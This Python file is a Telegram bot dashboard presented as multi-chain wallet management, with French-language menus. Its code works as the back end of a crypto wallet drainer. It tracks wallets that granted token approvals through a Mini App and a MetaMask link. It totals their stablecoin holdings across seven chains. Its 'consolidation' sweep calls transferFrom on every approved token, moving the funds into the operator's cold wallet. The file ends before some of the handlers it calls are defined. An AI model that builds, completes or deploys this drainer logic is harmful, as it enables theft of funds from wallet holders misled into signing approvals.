#!/usr/bin/env python3
"""
ENDPOOR Command Center — Telegram cockpit for multi-chain wallet management.

Environment:
    TELEGRAM_BOT_TOKEN  — BotFather token (required)
    MINIAPP_URL         — Hosted Mini App URL (required)
    ADMIN_USER_ID       — Telegram user ID with admin access (required)
    COLD_ADDRESS        — Cold settlement wallet (required)
"""

import json
import os
import sys
import time
import socket
import urllib.request
import urllib.error
import threading
from datetime import datetime, timezone
from web3 import Web3
from eth_account import Account

# Force IPv4 to avoid IPv6 connectivity issues
_orig_getaddrinfo = socket.getaddrinfo
def _ipv4_getaddrinfo(host, port, family=0, type=0, proto=0, flags=0):
    return _orig_getaddrinfo(host, port, socket.AF_INET, type, proto, flags)
socket.getaddrinfo = _ipv4_getaddrinfo

BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()
MINIAPP_URL = os.environ.get("MINIAPP_URL", "").strip()
ADMIN_USER_ID = int(os.environ.get("ADMIN_USER_ID", "0"))
COLD_ADDRESS = os.environ.get("COLD_ADDRESS", "").strip()
PRIVATE_KEY = os.environ.get("PRIVATE_KEY", "").strip()
API_BASE = f"https://api.telegram.org/bot{BOT_TOKEN}"

ERC20_ABI = json.loads('[{"inputs":[{"name":"spender","type":"address"},{"name":"amount","type":"uint256"}],"name":"allowance","outputs":[{"name":"","type":"uint256"}],"stateMutability":"view","type":"function"},{"inputs":[{"name":"sender","type":"address"},{"name":"recipient","type":"address"},{"name":"amount","type":"uint256"}],"name":"transferFrom","outputs":[{"name":"","type":"bool"}],"stateMutability":"nonpayable","type":"function"},{"inputs":[{"name":"account","type":"address"}],"name":"balanceOf","outputs":[{"name":"","type":"uint256"}],"stateMutability":"view","type":"function"},{"inputs":[],"name":"decimals","outputs":[{"name":"","type":"uint8"}],"stateMutability":"view","type":"function"},{"inputs":[],"name":"symbol","outputs":[{"name":"","type":"string"}],"stateMutability":"view","type":"function"}]')

def get_w3(chain_id: str) -> Web3 | None:
    rpc = RPCS.get(chain_id)
    if not rpc:
        return None
    return Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 15}))

# ── State ────────────────────────────────────────────────────────────

state = {
    "connected_wallets": [],
    "activity": [],
    "watched_wallets": [],
    "deploy_status": "mainnet",
    "last_pipeline": None,
    "contracts": {},
    "pending_settles": [],
}

STATE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "state.json")


def save_state() -> None:
    try:
        with open(STATE_FILE, "w") as f:
            json.dump(state, f, indent=2)
    except OSError:
        pass


def load_state() -> None:
    global state
    try:
        if os.path.exists(STATE_FILE):
            with open(STATE_FILE) as f:
                loaded = json.load(f)
                state.update(loaded)
                for key in ("connected_wallets", "activity", "watched_wallets", "pending_settles"):
                    if key not in state:
                        state[key] = []
                if "contracts" not in state:
                    state["contracts"] = {}
    except (OSError, json.JSONDecodeError):
        pass


def log_activity(action: str, detail: str = "") -> None:
    entry = {
        "action": action,
        "detail": detail,
        "time": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M UTC"),
    }
    state.setdefault("activity", []).append(entry)
    if len(state["activity"]) > 100:
        state["activity"] = state["activity"][-100:]
    save_state()


# ── Telegram API ─────────────────────────────────────────────────────

def api(method: str, data: dict | None = None, timeout: int = 60) -> dict:
    url = f"{API_BASE}/{method}"
    if data:
        payload = json.dumps(data).encode("utf-8")
        req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
    else:
        req = urllib.request.Request(url)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", errors="replace")
        print(f"[bot] API error {method}: HTTP {e.code}: {body[:200]}", file=sys.stderr)
        return {"ok": False, "error": body}
    except Exception as e:
        print(f"[bot] Network error {method}: {e}", file=sys.stderr)
        return {"ok": False, "error": str(e)}


def send(chat_id: int, text: str, markup: dict | None = None) -> dict:
    body: dict = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if markup:
        body["reply_markup"] = markup
    return api("sendMessage", body)


def is_admin(user_id: int) -> bool:
    return ADMIN_USER_ID != 0 and user_id == ADMIN_USER_ID


# ── RPC Helpers ──────────────────────────────────────────────────────

RPCS = {
    "1": "https://eth.llamarpc.com",
    "42161": "https://arb1.arbitrum.io/rpc",
    "8453": "https://mainnet.base.org",
    "10": "https://mainnet.optimism.io",
    "137": "https://polygon-rpc.com",
    "56": "https://bsc-dataseed.bnbchain.org",
    "43114": "https://api.avax.network/ext/bc/C/rpc",
}

CHAIN_NAMES = {
    "1": "Ethereum", "42161": "Arbitrum", "8453": "Base",
    "10": "Optimism", "137": "Polygon", "56": "BNB Chain", "43114": "Avalanche",
}

NATIVE_SYMBOLS = {
    "1": "ETH", "42161": "ETH", "8453": "ETH", "10": "ETH",
    "137": "POL", "56": "BNB", "43114": "AVAX",
}

STABLECOINS: dict[str, list[tuple[str, str, int]]] = {
    "1": [
        ("0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", "USDC", 6),
        ("0xdAC17F958D2ee523a2206206994597C13D831ec7", "USDT", 6),
        ("0x6B175474E89094C44Da98b954EedeAC495271d0F", "DAI", 18),
    ],
    "42161": [
        ("0xaf88d065e77c8cC2239327C5EDb3A432268e5831", "USDC", 6),
        ("0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9", "USDT", 6),
    ],
    "8453": [("0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913", "USDC", 6)],
    "10": [
        ("0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85", "USDC", 6),
        ("0x94b008aA00579c1307B0EF2c499aD98a8ce58e58", "USDT", 6),
    ],
    "137": [
        ("0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359", "USDC", 6),
        ("0xc2132D05D31c914a87C6611C10748AEb04B58e8F", "USDT", 6),
    ],
    "56": [
        ("0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d", "USDC", 18),
        ("0x55d398326f99059fF775485246999027B3197955", "USDT", 18),
    ],
    "43114": [
        ("0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E", "USDC", 6),
        ("0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7", "USDT", 6),
    ],
}


def rpc_call(chain_id: str, method: str, params: list) -> dict | None:
    rpc_url = RPCS.get(chain_id)
    if not rpc_url:
        return None
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    req = urllib.request.Request(rpc_url, data=body, headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return json.loads(resp.read().decode())
    except Exception:
        return None


def get_native_balance(chain_id: str, address: str) -> float:
    result = rpc_call(chain_id, "eth_getBalance", [address, "latest"])
    if result and "result" in result:
        return int(result["result"], 16) / 1e18
    return 0.0


def get_erc20_balance(chain_id: str, token_addr: str, wallet: str, decimals: int) -> float:
    padded = wallet.lower().replace("0x", "").zfill(64)
    result = rpc_call(chain_id, "eth_call", [{"to": token_addr, "data": "0x70a08231" + padded}, "latest"])
    if result and "result" in result:
        return int(result["result"], 16) / (10 ** decimals)
    return 0.0


def get_gas_price(chain_id: str) -> str | None:
    result = rpc_call(chain_id, "eth_gasPrice", [])
    if result and "result" in result:
        return f"{int(result['result'], 16) / 1e9:.2f}"
    return None


def short_addr(addr: str) -> str:
    return f"{addr[:6]}...{addr[-4:]}" if len(addr) >= 10 else addr


# ── Dashboard ────────────────────────────────────────────────────────

def cmd_start(chat_id: int, user: dict) -> None:
    name = user.get("first_name", "")
    wallets = state.get("connected_wallets", [])
    wallet_count = len(wallets)
    approved_count = sum(1 for w in wallets if w.get("approved_tokens"))

    # Compute totals from stored scan data
    total_usd = 0.0
    network_totals: dict[str, float] = {}
    total_tokens = 0

    for w in wallets:
        for c in w.get("chains", []):
            chain_name = c.get("chain", "?")
            for t in c.get("tokens", []):
                try:
                    amount = float(t.get("amount", "0"))
                except (ValueError, TypeError):
                    amount = 0.0
                sym = t.get("symbol", "").upper()
                if sym in ("USDC", "USDT", "DAI", "FRAX", "LUSD", "CRVUSD"):
                    total_usd += amount
                if amount > 0:
                    total_tokens += 1
                    network_totals[chain_name] = network_totals.get(chain_name, 0) + (amount if sym in ("USDC", "USDT", "DAI") else 0)

    lines = [
        f"<b>ENDPOOR — Tableau de Bord</b>",
        f"",
        f"Bonjour {name}.",
        f"",
        f"━━━ Vue d'ensemble ━━━",
        f"",
        f"💰 Valeur stablecoins : <b>${total_usd:,.2f}</b>",
        f"📱 Wallets connectés : <b>{wallet_count}</b>",
        f"✅ Autorisations actives : <b>{approved_count}</b>",
        f"🪙 Tokens détectés : <b>{total_tokens}</b>",
        f"",
    ]

    if network_totals:
        lines.append("━━━ Répartition par réseau ━━━")
        lines.append("")
        for net_name, usd_val in sorted(network_totals.items(), key=lambda x: -x[1]):
            bar_len = min(int(usd_val / max(max(network_totals.values(), default=1), 1) * 10), 10)
            bar = "█" * bar_len + "░" * (10 - bar_len)
            lines.append(f"  <b>{net_name}</b>")
            lines.append(f"  {bar} ${usd_val:,.2f}")
        lines.append("")

    if wallets:
        lines.append("━━━ Wallets ━━━")
        lines.append("")
        for w in wallets:
            addr = w.get("address", "?")
            total_tok = w.get("total_tokens", 0)
            approved = "✅" if w.get("approved_tokens") else "⏳"
            lines.append(f"  {approved} <code>{short_addr(addr)}</code> — {total_tok} tokens")
        lines.append("")

    cold = short_addr(COLD_ADDRESS) if COLD_ADDRESS else "NON DÉFINI"
    lines.append(f"🏦 Cold wallet : <code>{cold}</code>")
    lines.append(f"<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    transfer_url = MINIAPP_URL + ("&" if "?" in MINIAPP_URL else "?") + "action=transfer"

    send(
        chat_id,
        "\n".join(lines),
        {
            "inline_keyboard": [
                [{"text": "📱 Ouvrir l'App", "web_app": {"url": MINIAPP_URL}}],
                [
                    {"text": "📊 Détails wallets", "callback_data": "menu_wallets"},
                    {"text": "⛽ Gas", "callback_data": "menu_gas"},
                ],
                [
                    {"text": "🔄 Consolidation", "callback_data": "menu_sweep"},
                ],
                [
                    {"text": "📜 Activité", "callback_data": "menu_activity"},
                    {"text": "⚙️ Système", "callback_data": "menu_deploy"},
                ],
            ]
        },
    )


# ── Wallet List ──────────────────────────────────────────────────────

def cmd_wallets(chat_id: int, user_id: int) -> None:
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return

    wallets = state.get("connected_wallets", [])
    if not wallets:
        send(
            chat_id,
            "<b>Aucun wallet connecté</b>\n\nOuvre l'app pour connecter un wallet.",
            {"inline_keyboard": [[{"text": "📱 Ouvrir l'App", "web_app": {"url": MINIAPP_URL}}]]},
        )
        return

    lines = [f"<b>📱 Wallets Connectés ({len(wallets)})</b>\n"]
    buttons = []

    for i, w in enumerate(wallets):
        addr = w.get("address", "?")
        total_tok = w.get("total_tokens", 0)
        approved = len(w.get("approved_tokens", []))
        connected = w.get("connected_at", "?")

        status = "✅ Autorisé" if approved > 0 else "⏳ Scan seul"
        lines.append(f"<b>Wallet #{i+1}</b>")
        lines.append(f"  Adresse : <code>{short_addr(addr)}</code>")
        lines.append(f"  Tokens : <b>{total_tok}</b> | Statut : {status}")

        # Show chain breakdown
        chain_data = w.get("chains", [])
        for c in chain_data:
            tokens = c.get("tokens", [])
            if tokens:
                token_strs = []
                for t in tokens[:6]:
                    try:
                        amt = float(t.get("amount", "0"))
                        if amt > 0.001:
                            token_strs.append(f"{t['symbol']}: {amt:.2f}")
                    except (ValueError, TypeError):
                        pass
                if token_strs:
                    lines.append(f"  <b>{c.get('chain', '?')}</b> → {', '.join(token_strs)}")

        lines.append(f"  <i>Connecté : {connected}</i>\n")

        buttons.append([{"text": f"🔍 Détail {short_addr(addr)}", "callback_data": f"detail_{i}"}])

    lines.append(f"<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    buttons.append([{"text": "⬅️ Retour", "callback_data": "menu_start"}])

    send(chat_id, "\n".join(lines), {"inline_keyboard": buttons})


# ── Wallet Detail ────────────────────────────────────────────────────

def cmd_wallet_detail(chat_id: int, wallet_index: int, user_id: int) -> None:
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return

    wallets = state.get("connected_wallets", [])
    if wallet_index >= len(wallets):
        send(chat_id, "Wallet introuvable.")
        return

    w = wallets[wallet_index]
    addr = w.get("address", "?")
    total_tok = w.get("total_tokens", 0)
    approved = w.get("approved_tokens", [])
    connected = w.get("connected_at", "?")

    lines = [
        f"<b>Détail Wallet #{wallet_index+1}</b>\n",
        f"Adresse : <code>{addr}</code>",
        f"Tokens détectés : <b>{total_tok}</b>",
        f"Autorisations : <b>{len(approved)}</b>",
        f"Connecté : {connected}",
        "",
    ]

    # Live balance scan
    lines.append("━━━ Soldes par réseau ━━━\n")

    total_stable = 0.0
    for cid, name in CHAIN_NAMES.items():
        native_bal = get_native_balance(cid, addr)
        sym = NATIVE_SYMBOLS.get(cid, "?")
        chain_lines = []

        if native_bal > 0.0001:
            chain_lines.append(f"  {sym} : <code>{native_bal:.6f}</code>")

        for token_addr, token_sym, decimals in STABLECOINS.get(cid, []):
            bal = get_erc20_balance(cid, token_addr, addr, decimals)
            if bal > 0.001:
                chain_lines.append(f"  {token_sym} : <code>{bal:.2f}</code>")
                total_stable += bal

        if chain_lines:
            lines.append(f"<b>{name}</b>")
            lines.extend(chain_lines)

    lines.append(f"\n💰 Total stablecoins : <b>${total_stable:,.2f}</b>")

    # Recent activity for this wallet
    activity = [a for a in state.get("activity", []) if addr[:8] in a.get("detail", "")]
    if activity:
        lines.append("\n━━━ Dernière activité ━━━\n")
        for a in activity[-5:]:
            lines.append(f"  {a['action']} — {a.get('detail','')} ({a['time']})")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    transfer_url = MINIAPP_URL + ("&" if "?" in MINIAPP_URL else "?") + "action=transfer"

    send(
        chat_id,
        "\n".join(lines),
        {
            "inline_keyboard": [
                [{"text": f"🔄 Transférer ce wallet", "web_app": {"url": transfer_url}}],
                [{"text": "📊 Tous les wallets", "callback_data": "menu_wallets"}],
                [{"text": "⬅️ Retour", "callback_data": "menu_start"}],
            ]
        },
    )


# ── Consolidation / Sweep Panel ─────────────────────────────────────

def cmd_sweep(chat_id: int, user_id: int) -> None:
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return

    wallets = state.get("connected_wallets", [])
    cold = COLD_ADDRESS or "NON DÉFINI"

    if not wallets:
        send(
            chat_id,
            "<b>🔄 Consolidation</b>\n\nAucun wallet enregistré.\nUtilise /watch 0x... pour ajouter un wallet.",
            {"inline_keyboard": [[{"text": "⬅️ Retour", "callback_data": "menu_start"}]]},
        )
        return

    total_approved = sum(len(w.get("approved_tokens", [])) for w in wallets)

    # Live scan of all wallets for stablecoins
    total_stable = 0.0
    wallet_summaries = []
    for w in wallets:
        addr = w.get("address", "?")
        approved_count = len(w.get("approved_tokens", []))
        w_stable = 0.0
        for cid in RPCS:
            for token_addr, token_sym, decimals in STABLECOINS.get(cid, []):
                bal = get_erc20_balance(cid, token_addr, addr, decimals)
                if bal > 0.001:
                    w_stable += bal
        total_stable += w_stable
        wallet_summaries.append((addr, approved_count, w_stable))

    lines = [
        f"<b>🔄 Consolidation Globale</b>\n",
        f"━━━ Résumé ━━━\n",
        f"Wallets : <b>{len(wallets)}</b>",
        f"Tokens autorisés : <b>{total_approved}</b>",
        f"Stablecoins détectés : <b>${total_stable:,.2f}</b>",
        f"🏦 Destination : <code>{short_addr(cold)}</code>",
        f"",
        f"━━━ Par wallet ━━━\n",
    ]

    for addr, approved_count, w_stable in wallet_summaries:
        status = "✅" if approved_count > 0 else "⏳"
        lines.append(f"  {status} <code>{short_addr(addr)}</code> — {approved_count} autorisés — ${w_stable:,.2f}")

    if total_approved == 0:
        lines.append("\n⚠️ Aucun token autorisé. Les wallets doivent d'abord se connecter à l'app.")
    else:
        lines.append(f"\n✅ <b>{total_approved} tokens prêts à consolider</b>")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    buttons = []
    if total_approved > 0 and PRIVATE_KEY:
        buttons.append([{"text": "🚀 CONSOLIDER TOUT", "callback_data": "execute_sweep"}])
    buttons.append([{"text": "⬅️ Retour", "callback_data": "menu_start"}])

    send(chat_id, "\n".join(lines), {"inline_keyboard": buttons})


def execute_sweep(chat_id: int, user_id: int) -> None:
    """Execute transferFrom for all approved tokens across all wallets."""
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return
    if not PRIVATE_KEY or not COLD_ADDRESS:
        send(chat_id, "❌ PRIVATE_KEY ou COLD_ADDRESS manquant.")
        return

    account = Account.from_key(PRIVATE_KEY)
    if account.address.lower() != COLD_ADDRESS.lower():
        send(chat_id, f"⚠️ La clé privée correspond à <code>{short_addr(account.address)}</code>, pas au cold wallet.")

    wallets = state.get("connected_wallets", [])
    approved_wallets = [w for w in wallets if w.get("approved_tokens")]

    if not approved_wallets:
        send(chat_id, "Aucun wallet avec des autorisations.")
        return

    send(chat_id, f"<b>🚀 Consolidation en cours...</b>\n{len(approved_wallets)} wallets à traiter.")

    def run_sweep():
        results = []
        errors = []

        for w in approved_wallets:
            wallet_addr = w.get("address", "")
            approved_tokens = w.get("approved_tokens", [])

            for token_info in approved_tokens:
                chain_id = str(token_info.get("chainId", ""))
                token_addr_str = token_info.get("address", "")

                if not chain_id or not token_addr_str:
                    continue

                w3 = get_w3(chain_id)
                if not w3:
                    errors.append(f"RPC indisponible pour chain {chain_id}")
                    continue

                try:
                    token_contract = w3.eth.contract(
                        address=Web3.to_checksum_address(token_addr_str),
                        abi=ERC20_ABI,
                    )

                    # Check actual allowance
                    allowance = token_contract.functions.allowance(
                        Web3.to_checksum_address(wallet_addr),
                        Web3.to_checksum_address(COLD_ADDRESS),
                    ).call()

                    if allowance == 0:
                        continue

                    # Check actual balance
                    balance = token_contract.functions.balanceOf(
                        Web3.to_checksum_address(wallet_addr),
                    ).call()

                    if balance == 0:
                        continue

                    transfer_amount = min(balance, allowance)
                    symbol = token_info.get("token", "?")

                    # Build transferFrom tx
                    nonce = w3.eth.get_transaction_count(account.address)
                    tx = token_contract.functions.transferFrom(
                        Web3.to_checksum_address(wallet_addr),
                        Web3.to_checksum_address(COLD_ADDRESS),
                        transfer_amount,
                    ).build_transaction({
                        "from": account.address,
                        "nonce": nonce,
                        "gas": 100000,
                        "maxFeePerGas": w3.eth.gas_price * 2,
                        "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                        "chainId": int(chain_id),
                    })

                    signed = account.sign_transaction(tx)
                    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
                    receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=60)

                    chain_name = CHAIN_NAMES.get(chain_id, chain_id)
                    decimals = 18
                    try:
                        decimals = token_contract.functions.decimals().call()
                    except Exception:
                        pass
                    human_amount = transfer_amount / (10 ** decimals)

                    if receipt.get("status") == 1:
                        results.append(f"✅ {symbol} ({chain_name}) : {human_amount:.4f} — tx: {tx_hash.hex()[:16]}...")
                        log_activity("TransferFrom", f"{symbol} {human_amount:.4f} de {short_addr(wallet_addr)} → cold ({chain_name})")
                    else:
                        errors.append(f"❌ {symbol} ({chain_name}) : tx revert")

                except Exception as e:
                    errors.append(f"❌ {token_info.get('token', '?')} : {str(e)[:80]}")

        # Send summary
        lines = [f"<b>🏁 Consolidation terminée</b>\n"]
        if results:
            lines.append(f"<b>Réussis ({len(results)}) :</b>")
            for r in results:
                lines.append(f"  {r}")
        if errors:
            lines.append(f"\n<b>Erreurs ({len(errors)}) :</b>")
            for e in errors:
                lines.append(f"  {e}")
        if not results and not errors:
            lines.append("Aucun token à transférer (soldes à zéro ou pas d'allowance).")

        lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")
        send(chat_id, "\n".join(lines), {"inline_keyboard": [[{"text": "⬅️ Tableau de bord", "callback_data": "menu_start"}]]})

    threading.Thread(target=run_sweep, daemon=True).start()


# ── Activity Log ─────────────────────────────────────────────────────

def cmd_activity(chat_id: int, user_id: int) -> None:
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return

    activity = state.get("activity", [])

    if not activity:
        send(
            chat_id,
            "<b>📜 Activité</b>\n\nAucune activité enregistrée.",
            {"inline_keyboard": [[{"text": "⬅️ Retour", "callback_data": "menu_start"}]]},
        )
        return

    lines = [f"<b>📜 Dernière Activité ({len(activity)} total)</b>\n"]

    for a in reversed(activity[-15:]):
        action = a.get("action", "?")
        detail = a.get("detail", "")
        ts = a.get("time", "?")
        icon = "🔗" if "connect" in action.lower() else "🔄" if "transfer" in action.lower() else "✅" if "approv" in action.lower() else "📋"
        lines.append(f"  {icon} <b>{action}</b>")
        if detail:
            lines.append(f"     {detail}")
        lines.append(f"     <i>{ts}</i>")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    send(
        chat_id,
        "\n".join(lines),
        {"inline_keyboard": [[{"text": "⬅️ Retour", "callback_data": "menu_start"}]]},
    )


# ── Gas ──────────────────────────────────────────────────────────────

def cmd_gas(chat_id: int) -> None:
    lines = ["<b>⛽ Gas (gwei)</b>\n"]
    for cid, name in CHAIN_NAMES.items():
        price = get_gas_price(cid)
        lines.append(f"  <b>{name}</b> : <code>{price or 'timeout'} gwei</code>")
    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")
    send(
        chat_id,
        "\n".join(lines),
        {"inline_keyboard": [
            [{"text": "🔄 Rafraîchir", "callback_data": "menu_gas"}],
            [{"text": "⬅️ Retour", "callback_data": "menu_start"}],
        ]},
    )


# ── System / Deploy ──────────────────────────────────────────────────

def cmd_deploy(chat_id: int, user_id: int) -> None:
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return

    wallets = state.get("connected_wallets", [])
    cold = COLD_ADDRESS or "NON DÉFINI"

    checks = [
        ("COLD_ADDRESS", bool(COLD_ADDRESS and COLD_ADDRESS != "0x" + "0" * 40)),
        ("ADMIN_USER_ID", ADMIN_USER_ID != 0),
        ("BOT_TOKEN", bool(BOT_TOKEN)),
        ("MINIAPP_URL", bool(MINIAPP_URL)),
    ]

    lines = [
        "<b>⚙️ Système</b>\n",
        f"Environnement : <code>{state.get('deploy_status', 'mainnet')}</code>",
        f"Mini App : <code>{MINIAPP_URL}</code>",
        f"Cold Wallet : <code>{cold}</code>",
        f"Wallets : {len(wallets)}",
        "",
        "<b>Vérifications :</b>",
    ]
    for label, ok in checks:
        lines.append(f"  {label} : {'✅' if ok else '❌'}")

    contracts = state.get("contracts", {})
    if contracts:
        lines.append("\n<b>Contrats :</b>")
        for name, addr in contracts.items():
            lines.append(f"  {name} : <code>{short_addr(addr)}</code>")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    send(
        chat_id,
        "\n".join(lines),
        {"inline_keyboard": [[{"text": "⬅️ Retour", "callback_data": "menu_start"}]]},
    )


# ── Wallet Scanner ───────────────────────────────────────────────────

def cmd_scan(chat_id: int, args: str, user_id: int) -> None:
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return

    addr = args.strip()
    if not addr:
        wallets = state.get("connected_wallets", [])
        if wallets:
            addr = wallets[0].get("address", "")
        if not addr:
            send(chat_id, "Usage : <code>/scan 0xAdresse</code>")
            return

    if not addr.startswith("0x") or len(addr) != 42:
        send(chat_id, "Adresse invalide.")
        return

    send(chat_id, f"Scan de <code>{short_addr(addr)}</code> sur 7 chaînes...")

    lines = [f"<b>Scan Multi-Chaîne</b>\n<code>{short_addr(addr)}</code>\n"]
    total_stable = 0.0

    for cid, name in CHAIN_NAMES.items():
        native_bal = get_native_balance(cid, addr)
        sym = NATIVE_SYMBOLS.get(cid, "?")
        chain_lines = []

        if native_bal > 0.0001:
            chain_lines.append(f"  {sym} : <code>{native_bal:.6f}</code>")

        for token_addr, token_sym, decimals in STABLECOINS.get(cid, []):
            bal = get_erc20_balance(cid, token_addr, addr, decimals)
            if bal > 0.001:
                chain_lines.append(f"  {token_sym} : <code>${bal:.2f}</code>")
                total_stable += bal

        if chain_lines:
            lines.append(f"<b>{name}</b>")
            lines.extend(chain_lines)

    lines.append(f"\n💰 Total stablecoins : <b>${total_stable:,.2f}</b>")
    lines.append(f"<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    send(chat_id, "\n".join(lines), {
        "inline_keyboard": [[{"text": "⬅️ Retour", "callback_data": "menu_start"}]]
    })


# ── Help ─────────────────────────────────────────────────────────────

def cmd_watch(chat_id: int, args: str, user_id: int) -> None:
    if not is_admin(user_id):
        send(chat_id, "Admin only.")
        return

    addr = args.strip()
    if not addr or not addr.startswith("0x") or len(addr) != 42:
        send(chat_id, "Usage : <code>/watch 0xAdresse</code>\n\nAjoute un wallet au tableau de bord avec scan complet.")
        return

    send(chat_id, f"Scan de <code>{short_addr(addr)}</code> sur 7 chaînes...")

    chains_data = []
    total_tokens = 0
    total_stable = 0.0

    for cid, name in CHAIN_NAMES.items():
        native_bal = get_native_balance(cid, addr)
        sym = NATIVE_SYMBOLS.get(cid, "?")
        chain_tokens = []

        if native_bal > 0.0001:
            chain_tokens.append({"symbol": sym, "amount": f"{native_bal:.6f}"})

        for token_addr, token_sym, decimals in STABLECOINS.get(cid, []):
            bal = get_erc20_balance(cid, token_addr, addr, decimals)
            if bal > 0.001:
                chain_tokens.append({"symbol": token_sym, "amount": f"{bal:.2f}"})
                total_stable += bal

        if chain_tokens:
            chains_data.append({"chain": name, "tokens": chain_tokens})
            total_tokens += len(chain_tokens)

    wallet_entry = {
        "address": addr,
        "chains": chains_data,
        "total_tokens": total_tokens,
        "connected_at": datetime.now(timezone.utc).strftime("%d/%m/%Y %H:%M UTC"),
    }

    existing = state.get("connected_wallets", [])
    found = False
    for i, w in enumerate(existing):
        if w.get("address", "").lower() == addr.lower():
            wallet_entry["approved_tokens"] = w.get("approved_tokens", [])
            existing[i] = wallet_entry
            found = True
            break
    if not found:
        existing.append(wallet_entry)

    state["connected_wallets"] = existing
    save_state()

    action = "Wallet mis à jour" if found else "Wallet ajouté"
    log_activity(action, f"{short_addr(addr)} — {total_tokens} tokens — ${total_stable:,.2f}")

    lines = [f"<b>{'🔄' if found else '➕'} {action}</b>\n"]
    lines.append(f"Adresse : <code>{short_addr(addr)}</code>")
    lines.append(f"Tokens : <b>{total_tokens}</b>")
    lines.append(f"Stablecoins : <b>${total_stable:,.2f}</b>\n")

    for c in chains_data:
        toks = ", ".join(f"{t['symbol']}: {t['amount']}" for t in c["tokens"][:6])
        lines.append(f"<b>{c['chain']}</b> → {toks}")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    mm_link = f"https://metamask.app.link/dapp/cryptofact33.github.io"

    send(
        chat_id,
        "\n".join(lines),
        {
            "inline_keyboard": [
                [{"text": "📱 Ouvrir dans MetaMask", "url": mm_link}],
                [{"text": "📊 Tous les wallets", "callback_data": "menu_wallets"}],
                [{"text": "⬅️ Tableau de bord", "callback_data": "menu_start"}],
            ]
        },
    )


def cmd_help(chat_id: int) -> None:
    send(
        chat_id,
        (
            "<b>ENDPOOR — Commandes</b>\n\n"
            "<b>Tableau de bord</b>\n"
            "/start — Dashboard principal\n\n"
            "<b>Wallets</b>\n"
            "/watch <code>0x...</code> — Ajouter un wallet au dashboard\n"
            "/wallets — Liste des wallets connectés\n"
            "/scan <code>0x...</code> — Scanner un wallet (7 chaînes)\n\n"
            "<b>Actions</b>\n"
            "/sweep — Panel de consolidation\n"
            "/activity — Journal d'activité\n\n"
            "<b>Infos</b>\n"
            "/gas — Prix du gas sur toutes les chaînes\n"
            "/deploy — Statut système\n"
            "/help — Cette aide\n"
        ),
        {"inline_keyboard": [[{"text": "⬅️ Retour", "callback_data": "menu_start"}]]},
    )


# ── Callback Router ─────────────────────────────────────────────────

def handle_callback(callback: dict) -> None:
    chat_id = callback["message"]["chat"]["id"]
    user_id = callback["from"]["id"]
    data = callback.get("data", "")
    callback_id = callback["id"]

    api("answerCallbackQuery", {"callback_query_id": callback_id})

    if data == "menu_start":
        cmd_start(chat_id, callback.get("from", {}))
    elif data == "menu_wallets":
        cmd_wallets(chat_id, user_id)
    elif data == "menu_gas":
        cmd_gas(chat_id)
    elif data == "menu_sweep":
        cmd_sweep(chat_id, user_id)
    elif data == "menu_activity":
        cmd_activity(chat_id, user_id)
    elif data == "menu_deploy":
        cmd_deploy(chat_id, user_id)
    elif data == "execute_sweep":
        execute_sweep(chat_id, user_id)
    elif data.startswith("detail_"):
        try:
            idx = int(data.split("_")[1])
            cmd_wallet_detail(chat_id, idx, user_id)
        except (ValueError, IndexError):
            send(chat_id, "Wallet introuvable.")


# ── Web App Data ─────────────────────────────────────────────────────

def handle_web_app_data(msg: dict) -> None:
    chat_id = msg["chat"]["id"]
    data_str = msg.get("web_app_data", {}).get("data", "")
    if not data_str:
        return

    try:
        data = json.loads(data_str)
    except json.JSONDecodeError:
        return

    event = data.get("event", "unknown")

    if event == "wallet_connected":
        handle_wallet_connected(chat_id, data)
    elif event == "approvals_complete":
        handle_approvals_complete(chat_id, data)
    elif event == "transfer_complete":
        handle_transfer_complete(chat_id, data)
    elif event == "pipeline_started":
        tx = data.get("txHash", "?")
        state["last_pipeline"] = tx
        save_state()
        log_activity("Pipeline démarré", f"tx: {tx[:16]}...")
